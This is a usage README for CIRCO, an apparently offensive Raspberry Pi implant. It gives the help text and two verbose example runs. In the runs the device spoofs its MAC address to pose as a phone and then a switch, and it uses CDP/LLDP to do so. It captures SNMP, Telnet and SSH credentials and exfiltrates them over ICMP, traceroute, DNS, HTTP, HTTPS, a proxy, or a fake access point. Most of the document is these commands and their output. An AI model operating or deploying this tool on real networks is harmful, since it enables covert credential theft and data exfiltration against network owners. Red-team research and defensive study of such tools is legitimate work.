# CIRCO Usage
***
## Help

```
pi@circo-flat:/home/pi/circo/circo$ sudo ./circo.py

  ______ _____ ______   ______ _____
 / _____|_____|_____ \ / _____) ___ \
| /        _   _____) ) /    | |   | |
| |       | | (_____ (| |    | |   | |
| \_____ _| |_      | | \____| |___| |
 \______|_____)     |_|\______)_____/



Author: Emilio / @ekio_jp
Version: 1.4

usage: circo.py [-h] [-v] -i <eth0> [-p] [-t] [-d] [-w] [-s] [-x] [-a <wlan1>]

optional arguments:
  -h, --help     show this help message and exit
  -v, --verbose  Enable debugging
  -i <eth0>      Interface: eth0
  -p, --ping     PING exfiltration
  -t, --trace    Traceroute exfiltration
  -d, --dns      DNS exfiltration
  -w, --web      HTTP exfiltration
  -s, --ssl      HTTPS exfiltration
  -x, --prx      Proxy exfiltration
  -a <wlan1>     Wireles exfiltration
pi@circo-flat:/home/pi/circo/circo$
```

Using `-v` will print out the program flow and also when credentials been sent
out
The `-i eth0` is mandatory, we need a LAN NIC to be a Phone/Switch
Extraction modes are optional, you can combine 1 or all in any order
Note `-a wlan1` need a wireless NIC adaptor *capable* of packet injection, I
found using the onbord Raspberry PI wireless is unstable so I opt for a USB
wireless dongle (RT3080/RT3070) work out-of-the-box with Raspbian

## Running Examples

# Using ICMP (ping) for exfiltration and verbose mode

```
pi@circo-flat:/home/pi/circo/circo$ sudo ./circo.py -v -i eth0 -p
MAC change started - phone
MAC change ended - phone
CDP/LLDP discover started
CDP/LLDP discover ended
DHCP started
DHCP ended
Interface config started
Interface config ended
ARP gw started
ARP gw ended
CDPd started - phone
CDPd stoped (60sec) - phone (verbose 10sec)
LLDP started - phone
LLDPd stoped (60sec) - phone (verbose 10sec)
Wait 300sec for MAC & CDP cache to clear (verbose 10sec)
MAC change started - switch
MAC change ended - switch
Hostname setup - switch
CDPd started - switch
LLDP started - phone
SNMP config created
SNMP catcher started
CLI config created
TELNET catcher started
SSH catcher started
Sending credentials via ICMP
Credentials by line 300sec interval (20s verbose)
Sending credentials via ICMP
Credentials by line 300sec interval (20s verbose)
^C
pi@circo-flat:/home/pi/circo/circo$
```

# Using all possible exfiltration modes and verbose enable

```
pi@circo-demo:/home/pi/circo/circo$ sudo ./circo.py -v -i eth0 -p -t -d -w -s -x -a wlan1
MAC change started - phone
MAC change ended - phone
CDP/LLDP discover started
CDP/LLDP discover ended
DHCP started
DHCP ended
Interface config started
Interface config ended
ARP gw started
ARP gw ended
CDPd started - phone
CDPd stoped (60sec) - phone (verbose 10sec)
LLDP started - phone
LLDPd stoped (60sec) - phone (verbose 10sec)
Proxy Discovery started
Found DHCP option 252: http://10.10.10.1:88/proxy.pac
Proxy Discovery ended
Wait 300sec for MAC & CDP cache to clear (verbose 10sec)
MAC change started - switch
MAC change ended - switch
Hostname setup - switch
CDPd started - switch
LLDP started - phone
SNMP config created
SNMP catcher started
CLI config created
TELNET catcher started
SSH catcher started
WIFI monitor started
AP started
Sending credentials via Fake-AP
Sending credentials via ICMP
Sending credentials via Traceroute
Sending credentials via DNS
Sending credentials via HTTP
Sending credentials via HTTPS
Sending credentials via Proxy: 10.10.10.1:8080
Credentials by line 300sec interval (20s verbose)
^C
pi@circo-demo:/home/pi/circo/circo$
```
